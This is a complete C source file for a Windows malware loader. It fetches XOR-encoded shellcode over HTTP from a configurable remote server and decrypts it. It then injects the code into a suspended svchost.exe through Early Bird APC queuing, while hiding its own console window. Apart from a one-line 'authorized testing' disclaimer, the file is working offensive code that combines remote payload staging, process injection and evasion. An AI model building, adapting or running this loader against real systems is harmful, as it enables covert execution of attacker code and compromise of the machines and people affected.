// early_bird_winhttp_loader.c — staged shellcode (WinHTTP + XOR) + Early Bird APC injection
// Lab / authorized testing only. Not CreateRemoteThread — APC on primary thread before it runs.
#include <windows.h>
#include <winhttp.h>
#pragma comment(lib, "winhttp.lib")

#define XOR_KEY 0x69
#define SERVER L"CHANGE_ME"
#define PORT   8001
#define PATH   L"/shell.bin"

static void xor_decrypt(BYTE *p, SIZE_T s) {
    for (SIZE_T i = 0; i < s; i++)
        p[i] ^= XOR_KEY;
}

static BOOL download_shellcode(BYTE **out, DWORD *out_len) {
    HINTERNET hSession = NULL, hConnect = NULL, hRequest = NULL;
    DWORD size = 0x500000;
    DWORD read = 0, total = 0;
    DWORD cl_size = sizeof(size);
    BYTE *sc = NULL;
    BOOL ok = FALSE;

    hSession = WinHttpOpen(NULL, WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY, NULL, NULL, 0);
    if (!hSession) goto done;
    hConnect = WinHttpConnect(hSession, SERVER, PORT, 0);
    if (!hConnect) goto done;
    hRequest = WinHttpOpenRequest(hConnect, L"GET", PATH, NULL, NULL, NULL, 0);
    if (!hRequest) goto done;

    if (!WinHttpSendRequest(hRequest, NULL, 0, NULL, 0, 0, 0)) goto done;
    if (!WinHttpReceiveResponse(hRequest, NULL)) goto done;

    WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_CONTENT_LENGTH | WINHTTP_QUERY_FLAG_NUMBER,
                        WINHTTP_HEADER_NAME_BY_INDEX, &size, &cl_size, WINHTTP_NO_HEADER_INDEX);

    sc = (BYTE *)VirtualAlloc(NULL, size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!sc) goto done;

    while (WinHttpReadData(hRequest, sc + total, size - total, &read) && read)
        total += read;

    if (total < 256) goto done;

    xor_decrypt(sc, total);
    *out = sc;
    *out_len = total;
    ok = TRUE;

done:
    if (!ok && sc)
        VirtualFree(sc, 0, MEM_RELEASE);
    if (hRequest) WinHttpCloseHandle(hRequest);
    if (hConnect) WinHttpCloseHandle(hConnect);
    if (hSession) WinHttpCloseHandle(hSession);
    return ok;
}

static BOOL early_bird_inject(HANDLE hProcess, HANDLE hThread, BYTE *sc, DWORD sc_len) {
    LPVOID remote = VirtualAllocEx(hProcess, NULL, sc_len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    SIZE_T written = 0;

    if (!remote) return FALSE;
    if (!WriteProcessMemory(hProcess, remote, sc, sc_len, &written) || written != sc_len)
        return FALSE;

    /* Early Bird: queue APC on the suspended primary thread; runs when thread starts. */
    if (QueueUserAPC((PAPCFUNC)remote, hThread, 0) == 0)
        return FALSE;

    if (ResumeThread(hThread) == (DWORD)-1)
        return FALSE;

    return TRUE;
}

int WINAPI WinMain(HINSTANCE hInst, HINSTANCE hPrev, LPSTR lpCmdLine, int nShow) {
    STARTUPINFOW si = {0};
    PROCESS_INFORMATION pi = {0};
    BYTE *sc = NULL;
    DWORD sc_len = 0;
    WCHAR target[] = L"C:\\Windows\\System32\\svchost.exe";

    (void)hInst; (void)hPrev; (void)lpCmdLine; (void)nShow;

    ShowWindow(GetConsoleWindow(), SW_HIDE);
    si.cb = sizeof(si);

    if (!CreateProcessW(target, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi))
        return 1;

    if (!download_shellcode(&sc, &sc_len)) {
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return 1;
    }

    if (!early_bird_inject(pi.hProcess, pi.hThread, sc, sc_len)) {
        TerminateProcess(pi.hProcess, 1);
        VirtualFree(sc, 0, MEM_RELEASE);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return 1;
    }

    VirtualFree(sc, 0, MEM_RELEASE);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    ExitProcess(0);
    return 0;
}